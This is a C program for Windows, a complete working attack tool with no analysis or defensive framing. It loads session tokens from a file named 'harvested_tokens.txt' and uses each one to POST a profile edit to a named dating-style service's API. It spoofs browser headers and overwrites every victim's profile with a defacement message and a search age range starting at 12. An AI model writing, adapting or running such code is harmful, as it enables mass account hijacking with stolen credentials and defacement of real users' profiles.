#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <wininet.h>
#include <process.h>

#pragma comment(lib, "wininet.lib")

#define TOKEN_FILE "harvested_tokens.txt"
#define RESULT_FILE "edit_results.txt"
#define MAX_TOKENS 2048
#define MAX_TOKEN_LEN 512
#define USER_AGENT "Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
#define HOSTNAME "api.ashqua.ru"
#define EDIT_PATH "/user/edit"
#define JSON_BODY "{\"name\":\"Сlowns got PWNed by ITS! \",\"description\":\"hello world\",\"gender\":1,\"age\":18,\"searchGender\":2,\"searchAge\":[12,30],\"maxDistance\":50}"

static int parse_token_line(const char* line, char* token, int token_size) {
    const char* p = strstr(line, "Token: ");
    if (!p) return 0;
    p += 7;

    const char* end = strstr(p, " | ");
    if (!end) end = p + strlen(p);

    int len = (int)(end - p);
    if (len <= 0 || len >= token_size) return 0;
    strncpy_s(token, token_size, p, len);
    token[len] = '\0';
    return 1;
}

static int load_tokens(const char* filename, char tokens[MAX_TOKENS][MAX_TOKEN_LEN], int max_tokens) {
    FILE* file = NULL;
    if (fopen_s(&file, filename, "r") != 0 || !file) return 0;

    char line[1024];
    int count = 0;
    while (count < max_tokens && fgets(line, sizeof(line), file)) {
        char token[MAX_TOKEN_LEN] = {0};
        if (parse_token_line(line, token, sizeof(token))) {
            if (token[0] != '\0') {
                strncpy_s(tokens[count], MAX_TOKEN_LEN, token, _TRUNCATE);
                count++;
            }
        }
    }

    fclose(file);
    return count;
}

static int send_edit_request(const char* token, char* response, int response_size, DWORD* status_code) {
    HINTERNET hSession = InternetOpenA(USER_AGENT, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hSession) return -1;

    HINTERNET hConnect = InternetConnectA(hSession, HOSTNAME, INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConnect) {
        InternetCloseHandle(hSession);
        return -1;
    }

    HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", EDIT_PATH, "HTTP/1.1", NULL, NULL,
                                         INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hRequest) {
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hSession);
        return -1;
    }

    char headers[1024];
    sprintf_s(headers, sizeof(headers),
              "authorization: %s\r\n"
              "Content-Type: application/json\r\n"
              "Accept: application/json\r\n"
              "Origin: https://app.ashqua.ru\r\n"
              "Referer: https://app.ashqua.ru/\r\n"
              "User-Agent: %s\r\n",
              token, USER_AGENT);

    BOOL ok = HttpSendRequestA(hRequest, headers, (DWORD)strlen(headers), (LPVOID)JSON_BODY, (DWORD)strlen(JSON_BODY));
    if (!ok) {
        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hSession);
        return -1;
    }

    DWORD size = sizeof(DWORD);
    *status_code = 0;
    HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, status_code, &size, NULL);

    DWORD bytes_read = 0;
    int total_bytes = 0;
    while (InternetReadFile(hRequest, response + total_bytes, response_size - total_bytes - 1, &bytes_read) && bytes_read > 0) {
        total_bytes += bytes_read;
        if (total_bytes >= response_size - 1) break;
    }
    response[total_bytes] = '\0';

    InternetCloseHandle(hRequest);
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);
    return 0;
}

int main(void) {
    printf("=== ASHQUA USER EDIT POSTER ===\n");
    printf("Reading tokens from %s\n", TOKEN_FILE);

    static char tokens[MAX_TOKENS][MAX_TOKEN_LEN];
    int token_count = load_tokens(TOKEN_FILE, tokens, MAX_TOKENS);
    if (token_count <= 0) {
        printf("No tokens loaded from %s\n", TOKEN_FILE);
        return 1;
    }

    printf("Loaded %d tokens\n", token_count);

    FILE* result_file = NULL;
    if (fopen_s(&result_file, RESULT_FILE, "w") != 0 || !result_file) {
        printf("Failed to create %s\n", RESULT_FILE);
        return 1;
    }

    for (int i = 0; i < token_count; i++) {
        char response[8192] = {0};
        DWORD status_code = 0;
        Sleep(500);
        int rc = send_edit_request(tokens[i], response, sizeof(response), &status_code);
        if (rc == 0) {
            fprintf(result_file, "Token: %s | Status: %lu | Response: %s\n", tokens[i], status_code, response[0] ? response : "(empty)");
            printf("[%d/%d] Token ok: status=%lu\n", i + 1, token_count, status_code);
        } else {
            fprintf(result_file, "Token: %s | Status: ERROR | Response: %s\n", tokens[i], response[0] ? response : "send_failure");
            printf("[%d/%d] Token failed to send\n", i + 1, token_count);
        }
    }

    fclose(result_file);
    printf("Finished. Results in %s\n", RESULT_FILE);
    return 0;
}
